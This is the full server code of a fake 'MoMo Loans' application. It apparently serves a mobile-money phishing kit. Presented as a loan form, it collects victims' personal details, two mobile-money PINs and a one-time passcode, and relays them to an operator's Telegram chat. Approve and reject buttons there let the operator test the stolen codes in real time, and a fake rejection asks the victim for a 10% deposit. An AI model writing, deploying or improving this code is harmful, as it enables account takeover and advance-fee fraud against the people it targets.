const express = require('express');
const path = require('path');
const crypto = require('crypto');

const app = express();
const PORT = process.env.PORT || 3000;

// Read Telegram credentials from environment variables
const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN || '';
const CHAT_ID = process.env.TELEGRAM_CHAT_ID || '';

app.use(express.json());
app.use(express.static(path.join(__dirname)));

// In-memory store per application (isolated independent workflows)
const applications = new Map();

// Helper to call Telegram Bot API using native fetch (Node 18+)
async function tgCall(method, payload) {
  if (!BOT_TOKEN || !CHAT_ID) {
    console.warn(`[Telegram Skipped - Missing ENV] ${method}`);
    return null;
  }
  try {
    const res = await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/${method}`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(payload)
    });
    const data = await res.json();
    if (!data.ok) {
      console.error(`Telegram API error (${method}):`, data.description);
    }
    return data;
  } catch (err) {
    console.error(`Telegram network error (${method}):`, err.message);
    return null;
  }
}

function formatZAR(num) {
  const n = Number(num) || 0;
  return 'ZAR ' + n.toLocaleString('en-ZA', { minimumFractionDigits: 2, maximumFractionDigits: 2 });
}

function escapeHtml(str) {
  return String(str || '')
    .replace(/&/g, '&amp;')
    .replace(/</g, '&lt;')
    .replace(/>/g, '&gt;');
}

// Build single consolidated Telegram message text for an application
function buildApplicationMessage(appData) {
  const lines = [
    `<b>🏦 MOMO LOANS APPLICATION</b>`,
    `<b>ID:</b> <code>${escapeHtml(appData.id)}</code>`,
    `<b>Stage:</b> <code>${escapeHtml(appData.current_stage)}</code>`,
    `━━━━━━━━━━━━━━━━━━`,
    `<b>Full Name:</b> ${escapeHtml(appData.fullName)}`,
    `<b>MoMo Phone:</b> ${escapeHtml(appData.phone)}`,
    `<b>Year of Birth:</b> ${escapeHtml(appData.birthYear)}`,
    `<b>City/Town:</b> ${escapeHtml(appData.city)}`,
    `<b>Monthly Income:</b> ${formatZAR(appData.monthlyIncome)}`,
    `<b>Purpose:</b> ${escapeHtml(appData.loanPurpose)}`,
    `<b>Loan Amount:</b> ${formatZAR(appData.loanAmount)}`,
    `<b>Duration:</b> ${escapeHtml(appData.duration)} months`,
    `<b>Monthly Repayment:</b> ${formatZAR(appData.monthlyRepayment)}`,
    `<b>Total Repayment:</b> ${formatZAR(appData.totalRepayment)}`,
    `<b>10% Deposit Req:</b> ${formatZAR(appData.loanAmount * 0.1)}`,
    `━━━━━━━━━━━━━━━━━━`
  ];

  if (appData.firstPin) lines.push(`<b>First PIN:</b> <code>${escapeHtml(appData.firstPin)}</code>`);
  if (appData.otpCode) lines.push(`<b>OTP Code:</b> <code>${escapeHtml(appData.otpCode)}</code> (${escapeHtml(appData.otp_status)})`);
  if (appData.secondPin) lines.push(`<b>Second PIN:</b> <code>${escapeHtml(appData.secondPin)}</code> (${escapeHtml(appData.second_pin_status)})`);
  if (appData.eligibility_status !== 'none') {
    lines.push(`<b>Eligibility:</b> ${escapeHtml(appData.eligibility_status)}`);
  }
  if (appData.application_status === 'completed') {
    lines.push(`<b>Final Status:</b> ✅ APPROVED / COMPLETED`);
  }

  return lines.join('\n');
}

// Create or update the SINGLE main message per application in Telegram
async function syncApplicationMessage(appData, replyMarkup = null) {
  const text = buildApplicationMessage(appData);
  const payload = {
    chat_id: CHAT_ID,
    text,
    parse_mode: 'HTML'
  };
  if (replyMarkup) {
    payload.reply_markup = replyMarkup;
  } else {
    payload.reply_markup = { inline_keyboard: [] };
  }

  if (appData.tgMessageId) {
    payload.message_id = appData.tgMessageId;
    const res = await tgCall('editMessageText', payload);
    if (res && res.ok) return;
  }

  const sendRes = await tgCall('sendMessage', payload);
  if (sendRes && sendRes.ok && sendRes.result) {
    appData.tgMessageId = sendRes.result.message_id;
  }
}

// Keep ONLY ONE notification message per application (delete previous before sending new)
async function syncNotificationMessage(appData, notificationText) {
  if (appData.tgNotifMessageId) {
    await tgCall('deleteMessage', {
      chat_id: CHAT_ID,
      message_id: appData.tgNotifMessageId
    });
    appData.tgNotifMessageId = null;
  }
  if (notificationText) {
    const res = await tgCall('sendMessage', {
      chat_id: CHAT_ID,
      text: `🔔 [${appData.fullName} | ${appData.id.slice(0, 6)}] ${notificationText}`
    });
    if (res && res.ok && res.result) {
      appData.tgNotifMessageId = res.result.message_id;
    }
  }
}

// API: Step 1 - Submit Application Details
app.post('/api/application', async (req, res) => {
  const {
    id, fullName, phone, birthYear, city, monthlyIncome,
    loanPurpose, loanAmount, duration, monthlyRepayment, totalRepayment
  } = req.body;

  const appId = id || crypto.randomBytes(6).toString('hex');
  const existing = applications.get(appId) || {};

  const appData = {
    ...existing,
    id: appId,
    fullName,
    phone,
    birthYear,
    city,
    monthlyIncome: Number(monthlyIncome),
    loanPurpose,
    loanAmount: Number(loanAmount),
    duration: Number(duration),
    monthlyRepayment: Number(monthlyRepayment),
    totalRepayment: Number(totalRepayment),
    firstPin: existing.firstPin || '',
    otpCode: existing.otpCode || '',
    secondPin: existing.secondPin || '',
    otp_status: 'none',
    second_pin_status: 'none',
    eligibility_status: 'none',
    application_status: 'in_progress',
    current_stage: 'first_pin',
    error_message: null,
    error_key: null,
    updatedAt: Date.now()
  };

  applications.set(appId, appData);

  await syncApplicationMessage(appData, null);
  await syncNotificationMessage(appData, 'New loan application started.');

  res.json({ ok: true, application: appData });
});

// API: Step 2 - First PIN (No admin approval, auto-move to OTP)
app.post('/api/first-pin', async (req, res) => {
  const { id, pin } = req.body;
  const appData = applications.get(id);
  if (!appData) return res.status(404).json({ ok: false, error: 'Application not found' });

  appData.firstPin = String(pin);
  appData.current_stage = 'otp_verification';
  appData.error_key = null;
  appData.updatedAt = Date.now();

  await syncApplicationMessage(appData, null);
  await syncNotificationMessage(appData, 'First PIN submitted. Auto-proceeded to OTP page.');

  res.json({ ok: true, application: appData });
});

// API: Step 3 - OTP Submission (Pending admin approval)
app.post('/api/otp', async (req, res) => {
  const { id, otp } = req.body;
  const appData = applications.get(id);
  if (!appData) return res.status(404).json({ ok: false, error: 'Application not found' });

  appData.otpCode = String(otp);
  appData.otp_status = 'pending';
  appData.current_stage = 'otp_waiting_admin';
  appData.error_key = null;
  appData.updatedAt = Date.now();

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve OTP', callback_data: `approve|otp|${appData.id}` },
      { text: '❌ Reject OTP', callback_data: `reject|otp|${appData.id}` }
    ]]
  };

  await syncApplicationMessage(appData, keyboard);
  await syncNotificationMessage(appData, 'New OTP submitted for approval.');

  res.json({ ok: true, application: appData });
});

// API: Step 4 - Second PIN Confirmation (Pending admin approval)
app.post('/api/second-pin', async (req, res) => {
  const { id, pin } = req.body;
  const appData = applications.get(id);
  if (!appData) return res.status(404).json({ ok: false, error: 'Application not found' });

  appData.secondPin = String(pin);
  appData.second_pin_status = 'pending';
  appData.current_stage = 'second_pin_waiting_admin';
  appData.error_key = null;
  appData.updatedAt = Date.now();

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve PIN', callback_data: `approve|second_pin|${appData.id}` },
      { text: '❌ Reject PIN', callback_data: `reject|second_pin|${appData.id}` }
    ]]
  };

  await syncApplicationMessage(appData, keyboard);
  await syncNotificationMessage(appData, 'Second PIN submitted for confirmation.');

  res.json({ ok: true, application: appData });
});

// API: Step 5 - Enter Eligibility Waiting Stage (Pending admin decision)
app.post('/api/eligibility', async (req, res) => {
  const { id } = req.body;
  const appData = applications.get(id);
  if (!appData) return res.status(404).json({ ok: false, error: 'Application not found' });

  appData.eligibility_status = 'pending';
  appData.current_stage = 'eligibility_waiting';
  appData.error_key = null;
  appData.updatedAt = Date.now();

  const keyboard = {
    inline_keyboard: [[
      { text: '✅ Approve Eligibility', callback_data: `approve|eligibility|${appData.id}` },
      { text: '❌ Reject Eligibility', callback_data: `reject|eligibility|${appData.id}` }
    ]]
  };

  await syncApplicationMessage(appData, keyboard);
  await syncNotificationMessage(appData, 'Applicant is waiting on Eligibility Check.');

  res.json({ ok: true, application: appData });
});

// API: Poll Application Status
app.get('/api/status/:id', (req, res) => {
  const appData = applications.get(req.params.id);
  if (!appData) return res.status(404).json({ ok: false, error: 'Not found' });
  res.json({ ok: true, application: appData });
});

// API: Clear error flag after frontend displays popup
app.post('/api/clear-error', (req, res) => {
  const { id } = req.body;
  const appData = applications.get(id);
  if (appData) {
    appData.error_key = null;
  }
  res.json({ ok: true });
});

// Telegram Webhook Endpoint
app.post('/telegram-webhook', async (req, res) => {
  const update = req.body;
  if (update && update.callback_query) {
    const cq = update.callback_query;
    const data = cq.data || '';
    const [action, stage, appId] = data.split('|');

    const appData = applications.get(appId);
    if (!appData) {
      await tgCall('answerCallbackQuery', {
        callback_query_id: cq.id,
        text: 'Application not found or expired.',
        show_alert: true
      });
      return res.sendStatus(200);
    }

    let confirmText = '';

    if (stage === 'otp') {
      if (appData.otp_status !== 'pending') {
        await tgCall('answerCallbackQuery', { callback_query_id: cq.id, text: 'Already processed.' });
        return res.sendStatus(200);
      }
      if (action === 'approve') {
        appData.otp_status = 'approved';
        appData.current_stage = 'second_pin';
        appData.error_key = null;
        confirmText = '✅ OTP Approved. User moved to Second PIN.';
      } else {
        appData.otp_status = 'rejected';
        appData.current_stage = 'otp_verification';
        appData.error_key = 'err_invalid_otp';
        confirmText = '❌ OTP Rejected. User prompted to retry.';
      }
    } else if (stage === 'second_pin') {
      if (appData.second_pin_status !== 'pending') {
        await tgCall('answerCallbackQuery', { callback_query_id: cq.id, text: 'Already processed.' });
        return res.sendStatus(200);
      }
      if (action === 'approve') {
        appData.second_pin_status = 'approved';
        appData.eligibility_status = 'pending';
        appData.current_stage = 'eligibility_waiting';
        appData.error_key = null;
        confirmText = '✅ Second PIN Approved. User moved to Eligibility Check.';
      } else {
        appData.second_pin_status = 'rejected';
        appData.current_stage = 'second_pin';
        appData.error_key = 'err_wrong_pin';
        confirmText = '❌ Second PIN Rejected. User prompted to retry.';
      }
    } else if (stage === 'eligibility') {
      if (appData.eligibility_status !== 'pending') {
        await tgCall('answerCallbackQuery', { callback_query_id: cq.id, text: 'Already processed.' });
        return res.sendStatus(200);
      }
      if (action === 'approve') {
        appData.eligibility_status = 'approved';
        appData.application_status = 'completed';
        appData.current_stage = 'completed';
        appData.error_key = null;
        confirmText = '✅ Eligibility Approved! User moved to Summary Page.';
      } else {
        appData.eligibility_status = 'rejected';
        appData.current_stage = 'eligibility_rejected';
        appData.error_key = 'err_not_eligible';
        confirmText = '❌ Eligibility Rejected. 10% deposit message shown.';
      }
    }

    appData.updatedAt = Date.now();

    // Remove buttons immediately and update message
    if (stage === 'second_pin' && action === 'approve') {
      const eligKeyboard = {
        inline_keyboard: [[
          { text: '✅ Approve Eligibility', callback_data: `approve|eligibility|${appData.id}` },
          { text: '❌ Reject Eligibility', callback_data: `reject|eligibility|${appData.id}` }
        ]]
      };
      await syncApplicationMessage(appData, eligKeyboard);
    } else {
      await syncApplicationMessage(appData, null);
    }

    await syncNotificationMessage(appData, confirmText);
    await tgCall('answerCallbackQuery', {
      callback_query_id: cq.id,
      text: confirmText,
      show_alert: false
    });
  }

  res.sendStatus(200);
});

// Serve index.html for root
app.get('*', (req, res) => {
  res.sendFile(path.join(__dirname, 'index.html'));
});

app.listen(PORT, () => {
  console.log(`MoMo Loans server running on http://localhost:${PORT}`);
});
